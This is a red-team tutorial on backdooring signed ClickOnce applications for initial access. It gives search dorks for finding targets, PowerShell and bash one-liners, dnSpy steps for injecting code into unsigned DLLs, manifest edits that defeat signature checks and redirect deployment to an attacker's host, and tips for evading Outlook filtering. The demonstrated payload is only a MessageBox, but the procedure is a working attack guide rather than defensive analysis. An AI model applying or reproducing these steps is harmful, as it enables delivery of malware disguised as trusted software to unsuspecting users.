# ClickOnce

ClickOnce can be used as an avenue for initial access, as it allows non-administrative users to install and run executables which bypass MOTW. These executables are signed and run on .NET, allowing for easy backdoor functionality given the right configuration.

### Identifying Signed ClickOnce Applications

There's a few handy google dorks to find suitable targets. You're ideally looking for reputable, long existing domains, trustworthy signed cert, and are in-line with what you're targeting. Keep in mind that this vector is used in other methods (for example, having a cert yourself and manually signing your own ClickOnce application), so apply some caution and don't simply execute the first one you find.

#### Bing Dork:

```
inbody:"ClickOnce and .Net Framework Resources" AND filetype:htm
```

#### Google Dork:

```
intext:"ClickOnce and .NET Framework Resources" ext:html
```

Here's what a basic ClickOnce page looks like:

![](8c69cb28a8e346b9849e9845bbb0db682b51797f34249ad50dd2814d7b138246)

You can manually download the application via the install button, or otherwise use scripts designed to download them. I've used [GitHub - api0cradle/RedTeamScripts: Just some random Red Team Scripts that can be useful · GitHub](https://github.com/api0cradle/RedTeamScripts/blob/main/application_downloader.py) in the past, but there are a few issues with it failing to recursively create directories. Anyway, syntax to use the tool is something like:

```
python script.py -u <url to .application file> -o <output>
```

Depending on the configuration, the files may end in the .deploy extension. You can rename this with the following oneliners:

```
// PowerShell
gci -Path ".\\" -Recurse -Include "*.deploy" | Rename-Item -NewName { $_.Name -replace ".deploy",""}

//Bash
find . -type f -name "*.deploy" -exec bash -c 'mv "$1" "${1%.deploy}"' _ {} \;
```

You can inspect the signature at this point by reviewing the executable's properties. In the case of my app:

![](7db73eedbacc4a6bb55669805a2c42d745d71abe34dcc4457d1014dfcaa1cdd7)

### Backdooring the EXE

With everything in place and the files renamed, you need to identify where you can write your backdoor code. As the main executable is signed, modifying any content within it will cause the signature to be invalidated. This requires us to delve into the DLLs which are loaded by the application. We can identify unsigned DLLs with a simple PowerShell oneliner:

```
gci -Path ".\" -Filter "*.dll" -Recurse | Get-AuthenticodeSignature | Where-Object Status -ne 'Valid'
```

(This app has toooooons )

![](364aa9169990fe5ce6dfd7fc927396f903516ea6ffc0f9f903bd58aff3a2e360)

We have a general idea of what's unsigned, now we need to understand how the application calls them. The easiest way to do this is opening up dnSpy, reviewing the main entrypoint, and identifying methods stored in these libraries we can decompile. Here's an example:

![](401a9aedb5757484697ac175e5b90a41c22a8e74e1df6c5560e8a4f383bb6e72)

Once you've identified a call you can abuse, you can decompile the method by selecting "Edit Method" within the right click menu of dnSpy. Here's what the method I found looks like:

![](bb2165b605fb5176006bd511f0f8d6a24ab58dc2991501ada21fd47d3b1e130f)

(main function invocation of `InitialiseCentralLogger`from <app>logger.dll)

![](9563dc1e113fd6c46f7df0be170b569265cd182649d8dc23e56acdbdc28d8cb8)

Easy to understand and clean function that is ideal for modification / addition. To verify a POC, I usually implement a simple MessageBox call. As the method didn't have the System.Windows.Forms library instantiated, I simply imported it with the bottom right hand folder icon of dnSpy. After you've modified the code, recompile and you're done with dnSpy. Onto the boring monotonous fixes to the ClickOnce application now.

### Configuration Changes

Two files need to be edited for the application to install:

1. the .manifest file
2. the .application file.

Personally, I use quick LLMfu for these changes, but the process is good to understand.

##### .Manifest

1. You need to zero out the "publicKeyToken" value at the top of the file. This should look something like publicKeyToken="0000000000000000". This will avoid the signature verification process. I'm actually not sure if this is completely needed.
2. The hash digest for the backdoored DLL will need an update. You can generate this with `openssl dgst -binary -sha256 <DLL> | openssl enc -base64`. Ensure that the size of the DLL is the same as within the digest as well.

##### .Application

1. All publicKeyToken values should be set to zero
2. Update "deploymentProvider" value to the endpoint where you're hosting these files. This will make the .application file reach out to the specified destination.
3. Remove the entire "publisherIdentity" value and signature (again, not completely sure if necessary)
4. Generate a new hash digest for the .manifest file and update the value. `openssl dgst -binary -sha256 <app>.manfest | openssl enc -base64`
5. Ensure size of the .manifest value is correct
6. If the deployment install value is set to true, you'll need to rename all the files back to the prepended .deploy filename. You can use the below bash oneliner:

```
find -type f -not -name "*manifest" -and -not -name "*.cdf-ms" -exec mv {} {}.deploy
```

### Testing the Application Installation flow

You can test the ClickOnce application either by transferring all files to your windows host and running the .application file. Otherwise, you can browse to your web server and run the .application file. The prompt you should receive is something like this:

![](da59470c3f2bce428d6ebbea604b800041f546a8fc1980083429e0deade28e14)

If the user clicks "Open", it'll start the installation process.

![](0dc3fc0f49a88dd582a2ffd81714e991f483a3d6daad3f9df5684dff83f9534e)

![](0011e784cb00e2318e1c6a519682801aece03cc49dfdd3c100d9e41484e8701e)

Once the download is finished, a shortcut will appear on their desktop (if `co.v1:createDesktopShortcut="true"`). If they run it, the MessageBox should pop up, indicating execution.

![](78f2c692fe576d26d3dd11d565564efae14588e767c1494da40a8715db321d5a)

### Misc Notes

- You can chain this technique with the usage of a .appref-ms file instead of requiring them to accept the prompt via the browser. Unsure the applicability of this as you would require two addition steps (user downloading, user executing) opposed to just one, Regardless, you would create the file with the following format:

```
http://<IP>/<.application file location>, Culture=neutral, PublicKeyToken=0000000000000000, processorArchitecture=msil
```

- If you're able to get your hands on a certificate which is trusted at the machine or enterprise level, you are able to install ClickOnce applications silently. Praise be our lord and saviour ADCS.
- There's an option to specify an elevated prompt. Review the microsoft docs for the exact guidance, but if permission elevation is disabled the application won't run.
- Whilst both .application and .msref-ms files are blocked by outlook, you should be able to hide the .application URL behind an anchor tag to bypass spam filtering.

### Resources

[Less SmartScreen More Caffeine | SpecterOps Blog](https://specterops.io/blog/2023/06/07/less-smartscreen-more-caffeine-abusing-clickonce-for-trusted-code-execution/?source=rss----f05f8696e3cc---4)

[One Click to Compromise -- Fun With ClickOnce Deployment Manifests](https://blog.redxorblue.com/2020/07/one-click-to-compromise-fun-with.html)

[ClickOnce Deployment and Security - Visual Studio (Windows) | Microsoft Learn](https://learn.microsoft.com/en-us/visualstudio/deployment/clickonce-security-and-deployment?view=visualstudio)

Alh4zr3d

[ClickOnce | RobinDotNet's Blog](https://robindotnet.wordpress.com/tag/clickonce/)